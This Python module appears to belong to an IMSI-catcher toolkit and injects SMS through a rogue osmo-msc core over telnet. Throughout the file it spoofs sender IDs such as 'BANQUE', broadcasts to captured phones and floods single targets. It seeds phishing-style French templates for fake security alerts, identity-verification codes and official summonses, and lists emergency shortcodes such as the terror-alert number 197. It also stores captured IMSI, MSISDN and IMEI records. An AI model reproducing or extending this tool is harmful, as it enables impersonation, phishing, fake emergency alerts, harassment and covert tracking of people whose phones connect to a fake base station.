"""SMS injection via osmo-msc VTY interface"""

import telnetlib
import time
import logging
import threading
import queue
from datetime import datetime
from typing import List, Optional, Callable, Dict
from dataclasses import dataclass, field
from enum import Enum

logging.basicConfig(level=logging.INFO)
logger = logging.getLogger(__name__)


class SMSStatus(Enum):
    PENDING = "pending"
    SCHEDULED = "scheduled"
    SENT = "sent"
    DELIVERED = "delivered"
    FAILED = "failed"
    RETRY = "retry"


class SenderIDType(Enum):
    """Supported sender ID types"""
    ALPHANUMERIC = "alphanumeric"  # "ALERT", "BANQUE" (max 11 chars)
    NUMERIC = "numeric"            # "+33612345678" (max 15 digits)
    SHORTCODE = "shortcode"        # "36100", "80800" (5-6 digits)


@dataclass
class SenderID:
    """Sender ID configuration"""
    value: str
    type: SenderIDType = SenderIDType.ALPHANUMERIC

    def __post_init__(self):
        self.validate()

    def validate(self) -> bool:
        """Validate sender ID format"""
        if self.type == SenderIDType.ALPHANUMERIC:
            if len(self.value) > 11:
                raise ValueError(f"Alphanumeric SID max 11 chars, got {len(self.value)}")
            if not self.value.replace(' ', '').isalnum():
                raise ValueError("Alphanumeric SID must be alphanumeric")
        elif self.type == SenderIDType.NUMERIC:
            clean = self.value.replace('+', '').replace(' ', '')
            if len(clean) > 15:
                raise ValueError(f"Numeric SID max 15 digits, got {len(clean)}")
            if not clean.isdigit():
                raise ValueError("Numeric SID must contain only digits")
        elif self.type == SenderIDType.SHORTCODE:
            if not self.value.isdigit() or not (4 <= len(self.value) <= 6):
                raise ValueError("Shortcode must be 4-6 digits")
        return True

    @classmethod
    def auto_detect(cls, value: str) -> 'SenderID':
        """Auto-detect sender ID type from value"""
        clean = value.replace('+', '').replace(' ', '')

        if clean.isdigit():
            if len(clean) <= 6:
                return cls(value=value, type=SenderIDType.SHORTCODE)
            else:
                return cls(value=value, type=SenderIDType.NUMERIC)
        else:
            return cls(value=value, type=SenderIDType.ALPHANUMERIC)


@dataclass
class SIMProfile:
    """SIM profile for IMSI/MSISDN mapping"""
    imsi: str
    msisdn: str = ""
    imei: str = ""
    operator: str = ""
    country: str = ""
    notes: str = ""
    created_at: str = field(default_factory=lambda: datetime.utcnow().isoformat())


# GSM 03.40 SMS size limits
GSM7_MAX_CHARS = 160       # single-part GSM-7
GSM7_MULTIPART_MAX = 153   # UDH eats 7 chars
UCS2_MAX_CHARS = 70        # single-part UCS-2
UCS2_MULTIPART_MAX = 67    # UDH eats 3 chars


@dataclass
class SMSJob:
    """SMS send job"""
    id: int = 0
    dest_imsi: str = ""
    dest_msisdn: str = ""
    sender_msisdn: str = "ALERT"
    sender_imsi: str = ""
    text: str = ""
    priority: int = 0  # 0 = normal, 1 = high
    scheduled_time: Optional[datetime] = None
    status: SMSStatus = SMSStatus.PENDING
    created_at: str = field(default_factory=lambda: datetime.utcnow().isoformat())
    sent_at: Optional[str] = None
    delivered_at: Optional[str] = None
    error: Optional[str] = None
    retry_count: int = 0
    max_retries: int = 3
    is_multipart: bool = False
    part_number: int = 0
    total_parts: int = 1
    reference_id: int = 0


@dataclass
class SMSTemplate:
    """Reusable SMS template"""
    id: int = 0
    name: str = ""
    content: str = ""
    category: str = "general"
    variables: List[str] = field(default_factory=list)
    created_at: str = field(default_factory=lambda: datetime.utcnow().isoformat())
    usage_count: int = 0


@dataclass
class BroadcastJob:
    """Mass broadcast job"""
    id: int = 0
    name: str = ""
    sender_msisdn: str = ""
    message: str = ""
    target_imsis: List[str] = field(default_factory=list)
    status: str = "pending"
    total: int = 0
    sent: int = 0
    failed: int = 0
    created_at: str = field(default_factory=lambda: datetime.utcnow().isoformat())


class SMSInjector:
    """SMS injector via osmo-msc VTY"""

    def __init__(self,
                 msc_host: str = "127.0.0.1",
                 msc_port: int = 4254,
                 rate_limit: float = 10.0):
        self.host = msc_host
        self.port = msc_port
        self.rate_limit = rate_limit  # SMS per second
        self.tn: Optional[telnetlib.Telnet] = None
        self.lock = threading.Lock()
        self.job_queue: queue.Queue = queue.Queue()
        self.results: Dict[int, SMSJob] = {}
        self.job_counter = 0
        self.callbacks: List[Callable[[SMSJob], None]] = []
        self._running = False
        logger.info(f"SMSInjector initialized, MSC: {msc_host}:{msc_port}")

    def connect(self) -> bool:
        """Connect to osmo-msc VTY"""
        try:
            self.tn = telnetlib.Telnet(self.host, self.port, timeout=10)
            self.tn.read_until(b"OsmoMSC> ", timeout=5)
            logger.info("Connected to osmo-msc VTY")
            return True
        except Exception as e:
            logger.error(f"Failed to connect to osmo-msc: {e}")
            return False

    def disconnect(self):
        """Clean disconnect"""
        if self.tn:
            try:
                self.tn.write(b"exit\n")
                self.tn.close()
            except (OSError, EOFError):
                pass
            self.tn = None

    def _send_vty_command(self, cmd: str) -> str:
        """Send VTY command and return response"""
        with self.lock:
            if not self.tn:
                if not self.connect():
                    return ""

            try:
                self.tn.write(f"{cmd}\n".encode())
                response = self.tn.read_until(b"OsmoMSC> ", timeout=10)
                return response.decode('utf-8', errors='ignore')
            except Exception as e:
                logger.error(f"VTY command failed: {e}")
                self.tn = None
                return ""

    def send_sms(self, job: SMSJob) -> bool:
        """Send single SMS via VTY"""
        if not job.dest_imsi:
            job.status = SMSStatus.FAILED
            job.error = "No destination IMSI"
            return False

        # Escape special chars in message
        text = job.text.replace('"', '\\"').replace('\n', ' ')

        # VTY command
        cmd = f'subscriber imsi {job.dest_imsi} sms sender extension {job.sender_msisdn} send {text}'

        response = self._send_vty_command(cmd)

        if "SMS submitted" in response or "Short Message submitted" in response:
            job.status = SMSStatus.SENT
            job.sent_at = datetime.utcnow().isoformat()
            logger.info(f"SMS sent to {job.dest_imsi}")
            return True
        else:
            job.status = SMSStatus.FAILED
            job.error = response.strip()
            logger.warning(f"SMS failed to {job.dest_imsi}: {response}")
            return False

    def send_bulk(self,
                  jobs: List[SMSJob],
                  progress_callback: Optional[Callable[[int, int, bool], None]] = None) -> List[SMSJob]:
        """Bulk send with rate limiting"""
        if not self.connect():
            for job in jobs:
                job.status = SMSStatus.FAILED
                job.error = "Cannot connect to MSC"
            return jobs

        interval = 1.0 / self.rate_limit

        for i, job in enumerate(jobs):
            start = time.time()

            success = self.send_sms(job)
            self.results[job.id] = job

            # Progress callback
            if progress_callback:
                progress_callback(i + 1, len(jobs), success)

            # Notify registered callbacks
            for cb in self.callbacks:
                try:
                    cb(job)
                except Exception as e:
                    logger.error(f"Callback error: {e}")

            # Rate limiting
            elapsed = time.time() - start
            if elapsed < interval:
                time.sleep(interval - elapsed)

        self.disconnect()
        return jobs

    def broadcast(self,
                  imsi_list: List[str],
                  sender: str,
                  message: str,
                  progress_callback: Optional[Callable[[int, int, bool], None]] = None) -> BroadcastJob:
        """Broadcast message to IMSI list"""
        broadcast = BroadcastJob(
            id=self._next_job_id(),
            name=f"broadcast_{datetime.utcnow().strftime('%Y%m%d_%H%M%S')}",
            sender_msisdn=sender,
            message=message,
            target_imsis=imsi_list,
            total=len(imsi_list)
        )

        jobs = [
            SMSJob(
                id=self._next_job_id(),
                dest_imsi=imsi,
                sender_msisdn=sender,
                text=message
            )
            for imsi in imsi_list
        ]

        def track_progress(current, total, success):
            if success:
                broadcast.sent += 1
            else:
                broadcast.failed += 1
            if progress_callback:
                progress_callback(current, total, success)

        self.send_bulk(jobs, progress_callback=track_progress)

        broadcast.status = "completed"
        logger.info(f"Broadcast complete: {broadcast.sent}/{broadcast.total} sent")

        return broadcast

    def flood(self,
              target_imsi: str,
              sender: str,
              message: str,
              count: int = 100,
              progress_callback: Optional[Callable[[int, int, bool], None]] = None) -> BroadcastJob:
        """Flood SMS to single target"""
        imsi_list = [target_imsi] * count
        messages = [f"{message} #{i+1}" for i in range(count)]

        jobs = [
            SMSJob(
                id=self._next_job_id(),
                dest_imsi=target_imsi,
                sender_msisdn=sender,
                text=msg
            )
            for msg in messages
        ]

        broadcast = BroadcastJob(
            id=self._next_job_id(),
            name=f"flood_{target_imsi}_{datetime.utcnow().strftime('%Y%m%d_%H%M%S')}",
            sender_msisdn=sender,
            message=message,
            target_imsis=[target_imsi],
            total=count
        )

        def track_progress(current, total, success):
            if success:
                broadcast.sent += 1
            else:
                broadcast.failed += 1
            if progress_callback:
                progress_callback(current, total, success)

        self.send_bulk(jobs, progress_callback=track_progress)
        broadcast.status = "completed"

        return broadcast

    def schedule(self, job: SMSJob, delay_seconds: float = None,
                 scheduled_time: datetime = None):
        """Schedule SMS for delayed send"""
        if delay_seconds is None and scheduled_time:
            delay_seconds = (scheduled_time - datetime.utcnow()).total_seconds()
            if delay_seconds < 0:
                delay_seconds = 0

        job.status = SMSStatus.SCHEDULED
        job.scheduled_time = scheduled_time or datetime.utcnow()

        def delayed_send():
            time.sleep(max(0, delay_seconds))
            self.connect()
            self.send_sms_with_retry(job)
            self.disconnect()

        t = threading.Thread(target=delayed_send, daemon=True)
        t.start()
        logger.info(f"SMS scheduled to {job.dest_imsi} at {job.scheduled_time}")
        return job

    def send_sms_with_retry(self, job: SMSJob) -> bool:
        """Send SMS with automatic retry"""
        while job.retry_count <= job.max_retries:
            success = self.send_sms(job)

            if success:
                return True

            job.retry_count += 1
            job.status = SMSStatus.RETRY

            if job.retry_count <= job.max_retries:
                wait_time = 2 ** job.retry_count  # Exponential backoff
                logger.info(f"Retry {job.retry_count}/{job.max_retries} for {job.dest_imsi} in {wait_time}s")
                time.sleep(wait_time)

        job.status = SMSStatus.FAILED
        job.error = f"Failed after {job.max_retries} retries"
        return False

    def check_delivery_status(self, job: SMSJob) -> SMSStatus:
        """Check SMS delivery status"""
        if job.status != SMSStatus.SENT:
            return job.status

        # Query osmo-msc for SMS status
        response = self._send_vty_command(f"show sms {job.id}")

        if "delivered" in response.lower():
            job.status = SMSStatus.DELIVERED
            job.delivered_at = datetime.utcnow().isoformat()
            logger.info(f"SMS {job.id} delivered to {job.dest_imsi}")
        elif "failed" in response.lower() or "error" in response.lower():
            job.status = SMSStatus.FAILED
            job.error = "Delivery failed"

        return job.status

    def split_long_sms(self, text: str) -> List[str]:
        """Split long message into multipart"""
        # Check if GSM-7 compatible
        gsm7_chars = set('@£$¥èéùìòÇ\nØø\rÅåΔ_ΦΓΛΩΠΨΣΘΞ !"#¤%&\'()*+,-./0123456789:;<=>?¡ABCDEFGHIJKLMNOPQRSTUVWXYZÄÖÑÜ§¿abcdefghijklmnopqrstuvwxyzäöñüà')
        is_gsm7 = all(c in gsm7_chars for c in text)

        if is_gsm7:
            max_single = GSM7_MAX_CHARS
            max_multi = GSM7_MULTIPART_MAX
        else:
            max_single = UCS2_MAX_CHARS
            max_multi = UCS2_MULTIPART_MAX

        if len(text) <= max_single:
            return [text]

        # Split into parts
        parts = []
        remaining = text
        while remaining:
            parts.append(remaining[:max_multi])
            remaining = remaining[max_multi:]

        return parts

    def send_long_sms(self, job: SMSJob) -> List[SMSJob]:
        """Send long multipart SMS"""
        parts = self.split_long_sms(job.text)

        if len(parts) == 1:
            self.send_sms_with_retry(job)
            return [job]

        reference_id = self._next_job_id()
        jobs = []

        for i, part_text in enumerate(parts):
            part_job = SMSJob(
                id=self._next_job_id(),
                dest_imsi=job.dest_imsi,
                dest_msisdn=job.dest_msisdn,
                sender_msisdn=job.sender_msisdn,
                text=part_text,
                priority=job.priority,
                is_multipart=True,
                part_number=i + 1,
                total_parts=len(parts),
                reference_id=reference_id,
                max_retries=job.max_retries
            )

            self.send_sms_with_retry(part_job)
            jobs.append(part_job)

            # Small delay between parts
            time.sleep(0.5)

        logger.info(f"Long SMS sent in {len(parts)} parts to {job.dest_imsi}")
        return jobs

    def _next_job_id(self) -> int:
        self.job_counter += 1
        return self.job_counter

    def register_callback(self, callback: Callable[[SMSJob], None]):
        """Register callback called after each send"""
        self.callbacks.append(callback)

    def get_subscriber_info(self, imsi: str) -> Dict:
        """Get subscriber info from HLR via VTY"""
        response = self._send_vty_command(f"show subscriber imsi {imsi}")

        info = {'imsi': imsi, 'raw': response}

        # Parse response
        for line in response.split('\n'):
            if 'MSISDN:' in line:
                info['msisdn'] = line.split(':')[1].strip()
            elif 'IMEI:' in line:
                info['imei'] = line.split(':')[1].strip()
            elif 'LAC:' in line:
                info['lac'] = line.split(':')[1].strip()

        return info

    def list_subscribers(self) -> List[Dict]:
        """List all connected subscribers"""
        response = self._send_vty_command("show subscriber all")

        subscribers = []
        for line in response.split('\n'):
            if line.strip().startswith('IMSI:'):
                imsi = line.split(':')[1].strip().split()[0]
                subscribers.append({'imsi': imsi})

        return subscribers


# Singleton
_injector: Optional[SMSInjector] = None

def get_injector(host: str = "127.0.0.1", port: int = 4254) -> SMSInjector:
    global _injector
    if _injector is None:
        _injector = SMSInjector(host, port)
    return _injector


import sqlite3
import os

TEMPLATES_DB = os.environ.get('TEMPLATES_DB_PATH', 'imsi_catcher.db')


class SMSTemplateManager:
    """Persistent SMS template manager"""

    def __init__(self, db_path: str = TEMPLATES_DB):
        self.db_path = db_path
        self._init_db()

    def _init_db(self):
        """Initialize templates table"""
        conn = sqlite3.connect(self.db_path)
        conn.execute('''
            CREATE TABLE IF NOT EXISTS sms_templates (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                name TEXT UNIQUE NOT NULL,
                content TEXT NOT NULL,
                category TEXT DEFAULT 'general',
                variables TEXT,
                created_at TEXT DEFAULT (datetime('now')),
                updated_at TEXT DEFAULT (datetime('now')),
                usage_count INTEGER DEFAULT 0
            )
        ''')
        conn.commit()
        conn.close()

    def create(self, name: str, content: str, category: str = 'general',
               variables: List[str] = None) -> int:
        """Create new template"""
        conn = sqlite3.connect(self.db_path)
        try:
            cursor = conn.execute('''
                INSERT INTO sms_templates (name, content, category, variables)
                VALUES (?, ?, ?, ?)
            ''', (name, content, category, ','.join(variables or [])))
            conn.commit()
            return cursor.lastrowid
        except sqlite3.IntegrityError:
            return -1
        finally:
            conn.close()

    def get(self, template_id: int = None, name: str = None) -> Optional[SMSTemplate]:
        """Get template by ID or name"""
        conn = sqlite3.connect(self.db_path)
        conn.row_factory = sqlite3.Row

        if template_id:
            cursor = conn.execute('SELECT * FROM sms_templates WHERE id = ?', (template_id,))
        elif name:
            cursor = conn.execute('SELECT * FROM sms_templates WHERE name = ?', (name,))
        else:
            conn.close()
            return None

        row = cursor.fetchone()
        conn.close()

        if not row:
            return None

        return SMSTemplate(
            id=row['id'],
            name=row['name'],
            content=row['content'],
            category=row['category'],
            variables=row['variables'].split(',') if row['variables'] else [],
            created_at=row['created_at'],
            usage_count=row['usage_count']
        )

    def list_all(self, category: str = None) -> List[SMSTemplate]:
        """List all templates"""
        conn = sqlite3.connect(self.db_path)
        conn.row_factory = sqlite3.Row

        if category:
            cursor = conn.execute(
                'SELECT * FROM sms_templates WHERE category = ? ORDER BY usage_count DESC',
                (category,)
            )
        else:
            cursor = conn.execute('SELECT * FROM sms_templates ORDER BY usage_count DESC')

        templates = []
        for row in cursor.fetchall():
            templates.append(SMSTemplate(
                id=row['id'],
                name=row['name'],
                content=row['content'],
                category=row['category'],
                variables=row['variables'].split(',') if row['variables'] else [],
                created_at=row['created_at'],
                usage_count=row['usage_count']
            ))

        conn.close()
        return templates

    def update(self, template_id: int, content: str = None,
               category: str = None) -> bool:
        """Update template"""
        conn = sqlite3.connect(self.db_path)

        updates = []
        params = []

        if content:
            updates.append("content = ?")
            params.append(content)
        if category:
            updates.append("category = ?")
            params.append(category)

        if not updates:
            conn.close()
            return False

        updates.append("updated_at = datetime('now')")
        params.append(template_id)

        conn.execute(f'''
            UPDATE sms_templates SET {', '.join(updates)} WHERE id = ?
        ''', params)
        conn.commit()
        conn.close()
        return True

    def delete(self, template_id: int) -> bool:
        """Delete template"""
        conn = sqlite3.connect(self.db_path)
        cursor = conn.execute('DELETE FROM sms_templates WHERE id = ?', (template_id,))
        deleted = cursor.rowcount > 0
        conn.commit()
        conn.close()
        return deleted

    def render(self, template_id: int = None, name: str = None,
               **variables) -> Optional[str]:
        """Render template with variables"""
        template = self.get(template_id, name)
        if not template:
            return None

        content = template.content
        for var, value in variables.items():
            content = content.replace(f'{{{var}}}', str(value))

        # Increment usage count
        conn = sqlite3.connect(self.db_path)
        conn.execute(
            'UPDATE sms_templates SET usage_count = usage_count + 1 WHERE id = ?',
            (template.id,)
        )
        conn.commit()
        conn.close()

        return content

    def seed_defaults(self):
        """Add default templates"""
        defaults = [
            ("alert_security", "ALERTE SECURITE: {message}. Verifiez immediatement.", "alert", ["message"]),
            ("verify_identity", "VERIFICATION: Code {code}. Confirmez votre identite.", "verify", ["code"]),
            ("info_general", "INFO: {message}", "info", ["message"]),
            ("convocation", "ALERT: Vous etes convoque le {date} a {heure} au {lieu}.", "official", ["date", "heure", "lieu"]),
            ("urgent", "URGENT: {message}. Contactez le {numero}.", "urgent", ["message", "numero"]),
        ]

        for name, content, category, variables in defaults:
            self.create(name, content, category, variables)


# Singleton template manager
_template_manager: Optional[SMSTemplateManager] = None

def get_template_manager() -> SMSTemplateManager:
    global _template_manager
    if _template_manager is None:
        _template_manager = SMSTemplateManager()
    return _template_manager


class SIMProfileManager:
    """SIM profile manager (IMSI <-> MSISDN)"""

    def __init__(self, db_path: str = TEMPLATES_DB):
        self.db_path = db_path
        self._init_db()

    def _init_db(self):
        """Initialize SIM profiles table"""
        conn = sqlite3.connect(self.db_path)
        conn.execute('''
            CREATE TABLE IF NOT EXISTS sim_profiles (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                imsi TEXT UNIQUE NOT NULL,
                msisdn TEXT,
                imei TEXT,
                operator TEXT,
                country TEXT,
                mcc TEXT,
                mnc TEXT,
                notes TEXT,
                first_seen TEXT DEFAULT (datetime('now')),
                last_seen TEXT DEFAULT (datetime('now')),
                sms_count INTEGER DEFAULT 0,
                active INTEGER DEFAULT 1
            )
        ''')
        conn.commit()
        conn.close()

    def add_or_update(self, profile: SIMProfile) -> int:
        """Add or update SIM profile"""
        conn = sqlite3.connect(self.db_path)

        # Check if exists
        cursor = conn.execute(
            'SELECT id FROM sim_profiles WHERE imsi = ?',
            (profile.imsi,)
        )
        existing = cursor.fetchone()

        if existing:
            # Update
            conn.execute('''
                UPDATE sim_profiles SET
                    msisdn = COALESCE(?, msisdn),
                    imei = COALESCE(?, imei),
                    operator = COALESCE(?, operator),
                    country = COALESCE(?, country),
                    notes = COALESCE(?, notes),
                    last_seen = datetime('now')
                WHERE imsi = ?
            ''', (
                profile.msisdn or None,
                profile.imei or None,
                profile.operator or None,
                profile.country or None,
                profile.notes or None,
                profile.imsi
            ))
            conn.commit()
            conn.close()
            return existing[0]
        else:
            # Insert
            # Extract MCC/MNC from IMSI
            mcc = profile.imsi[:3] if len(profile.imsi) >= 3 else ""
            mnc = profile.imsi[3:5] if len(profile.imsi) >= 5 else ""

            cursor = conn.execute('''
                INSERT INTO sim_profiles (imsi, msisdn, imei, operator, country, mcc, mnc, notes)
                VALUES (?, ?, ?, ?, ?, ?, ?, ?)
            ''', (
                profile.imsi,
                profile.msisdn,
                profile.imei,
                profile.operator or self._lookup_operator(mcc, mnc),
                profile.country or self._lookup_country(mcc),
                mcc,
                mnc,
                profile.notes
            ))
            conn.commit()
            profile_id = cursor.lastrowid
            conn.close()
            return profile_id

    def get(self, imsi: str) -> Optional[SIMProfile]:
        """Get profile by IMSI"""
        conn = sqlite3.connect(self.db_path)
        conn.row_factory = sqlite3.Row
        cursor = conn.execute(
            'SELECT * FROM sim_profiles WHERE imsi = ?',
            (imsi,)
        )
        row = cursor.fetchone()
        conn.close()

        if not row:
            return None

        return SIMProfile(
            imsi=row['imsi'],
            msisdn=row['msisdn'] or "",
            imei=row['imei'] or "",
            operator=row['operator'] or "",
            country=row['country'] or "",
            notes=row['notes'] or "",
            created_at=row['first_seen']
        )

    def get_by_msisdn(self, msisdn: str) -> Optional[SIMProfile]:
        """Get profile by MSISDN"""
        conn = sqlite3.connect(self.db_path)
        conn.row_factory = sqlite3.Row
        cursor = conn.execute(
            'SELECT * FROM sim_profiles WHERE msisdn = ?',
            (msisdn,)
        )
        row = cursor.fetchone()
        conn.close()

        if not row:
            return None

        return SIMProfile(
            imsi=row['imsi'],
            msisdn=row['msisdn'] or "",
            imei=row['imei'] or "",
            operator=row['operator'] or "",
            country=row['country'] or "",
            notes=row['notes'] or "",
            created_at=row['first_seen']
        )

    def list_all(self, active_only: bool = True) -> List[SIMProfile]:
        """List all profiles"""
        conn = sqlite3.connect(self.db_path)
        conn.row_factory = sqlite3.Row

        if active_only:
            cursor = conn.execute(
                'SELECT * FROM sim_profiles WHERE active = 1 ORDER BY last_seen DESC'
            )
        else:
            cursor = conn.execute(
                'SELECT * FROM sim_profiles ORDER BY last_seen DESC'
            )

        profiles = []
        for row in cursor.fetchall():
            profiles.append(SIMProfile(
                imsi=row['imsi'],
                msisdn=row['msisdn'] or "",
                imei=row['imei'] or "",
                operator=row['operator'] or "",
                country=row['country'] or "",
                notes=row['notes'] or "",
                created_at=row['first_seen']
            ))

        conn.close()
        return profiles

    def increment_sms_count(self, imsi: str):
        """Increment SMS count for IMSI"""
        conn = sqlite3.connect(self.db_path)
        conn.execute(
            'UPDATE sim_profiles SET sms_count = sms_count + 1, last_seen = datetime(\'now\') WHERE imsi = ?',
            (imsi,)
        )
        conn.commit()
        conn.close()

    def delete(self, imsi: str) -> bool:
        """Delete profile (soft delete)"""
        conn = sqlite3.connect(self.db_path)
        cursor = conn.execute(
            'UPDATE sim_profiles SET active = 0 WHERE imsi = ?',
            (imsi,)
        )
        deleted = cursor.rowcount > 0
        conn.commit()
        conn.close()
        return deleted

    def _lookup_operator(self, mcc: str, mnc: str) -> str:
        """Lookup operator by MCC/MNC"""
        operators = {
            ('208', '01'): 'Orange France',
            ('208', '10'): 'SFR',
            ('208', '15'): 'Free Mobile',
            ('208', '20'): 'Bouygues Telecom',
            ('208', '26'): 'NRJ Mobile',
            ('208', '00'): 'Orange France',
            # Belgique
            ('206', '01'): 'Proximus',
            ('206', '10'): 'Orange Belgium',
            ('206', '20'): 'Base',
            # Suisse
            ('228', '01'): 'Swisscom',
            ('228', '02'): 'Sunrise',
            ('228', '03'): 'Salt',
        }
        return operators.get((mcc, mnc), f"MCC:{mcc} MNC:{mnc}")

    def _lookup_country(self, mcc: str) -> str:
        """Lookup country by MCC"""
        countries = {
            '208': 'France',
            '206': 'Belgique',
            '228': 'Suisse',
            '222': 'Italie',
            '214': 'Espagne',
            '262': 'Allemagne',
            '234': 'Royaume-Uni',
            '310': 'États-Unis',
            '311': 'États-Unis',
            '604': 'Maroc',
            '603': 'Algérie',
            '605': 'Tunisie',
        }
        return countries.get(mcc, f"MCC:{mcc}")


class ShortcodeManager:
    """SMS shortcode manager"""

    def __init__(self, db_path: str = TEMPLATES_DB):
        self.db_path = db_path
        self._init_db()

    def _init_db(self):
        """Initialize shortcodes table"""
        conn = sqlite3.connect(self.db_path)
        conn.execute('''
            CREATE TABLE IF NOT EXISTS shortcodes (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                code TEXT UNIQUE NOT NULL,
                name TEXT NOT NULL,
                description TEXT,
                category TEXT DEFAULT 'custom',
                active INTEGER DEFAULT 1,
                created_at TEXT DEFAULT (datetime('now'))
            )
        ''')
        conn.commit()
        conn.close()

        # Seed defaults
        self._seed_defaults()

    def _seed_defaults(self):
        """Add default shortcodes"""
        defaults = [
            ('36100', 'Numéro court générique', 'Services généraux', 'service'),
            ('80800', 'Numéro gratuit', 'Hotline gratuite', 'service'),
            ('114', 'Urgences sourds', 'Numéro urgence SMS', 'emergency'),
            ('197', 'Alerte attentat', 'Alerte population', 'emergency'),
            ('38000', 'Marketing', 'SMS marketing standard', 'marketing'),
        ]

        conn = sqlite3.connect(self.db_path)
        for code, name, desc, cat in defaults:
            try:
                conn.execute(
                    'INSERT OR IGNORE INTO shortcodes (code, name, description, category) VALUES (?, ?, ?, ?)',
                    (code, name, desc, cat)
                )
            except sqlite3.IntegrityError:
                pass
        conn.commit()
        conn.close()

    def add(self, code: str, name: str, description: str = "", category: str = "custom") -> int:
        """Add custom shortcode"""
        conn = sqlite3.connect(self.db_path)
        try:
            cursor = conn.execute(
                'INSERT INTO shortcodes (code, name, description, category) VALUES (?, ?, ?, ?)',
                (code, name, description, category)
            )
            conn.commit()
            return cursor.lastrowid
        except sqlite3.IntegrityError:
            return -1
        finally:
            conn.close()

    def list_all(self) -> List[Dict]:
        """List all shortcodes"""
        conn = sqlite3.connect(self.db_path)
        conn.row_factory = sqlite3.Row
        cursor = conn.execute('SELECT * FROM shortcodes WHERE active = 1 ORDER BY code')

        shortcodes = [dict(row) for row in cursor.fetchall()]
        conn.close()
        return shortcodes

    def get(self, code: str) -> Optional[Dict]:
        """Get shortcode by code"""
        conn = sqlite3.connect(self.db_path)
        conn.row_factory = sqlite3.Row
        cursor = conn.execute('SELECT * FROM shortcodes WHERE code = ?', (code,))
        row = cursor.fetchone()
        conn.close()
        return dict(row) if row else None

    def delete(self, code: str) -> bool:
        """Delete shortcode"""
        conn = sqlite3.connect(self.db_path)
        cursor = conn.execute('UPDATE shortcodes SET active = 0 WHERE code = ?', (code,))
        deleted = cursor.rowcount > 0
        conn.commit()
        conn.close()
        return deleted


# Singletons
_sim_manager: Optional[SIMProfileManager] = None
_shortcode_manager: Optional[ShortcodeManager] = None

def get_sim_manager() -> SIMProfileManager:
    global _sim_manager
    if _sim_manager is None:
        _sim_manager = SIMProfileManager()
    return _sim_manager

def get_shortcode_manager() -> ShortcodeManager:
    global _shortcode_manager
    if _shortcode_manager is None:
        _shortcode_manager = ShortcodeManager()
    return _shortcode_manager
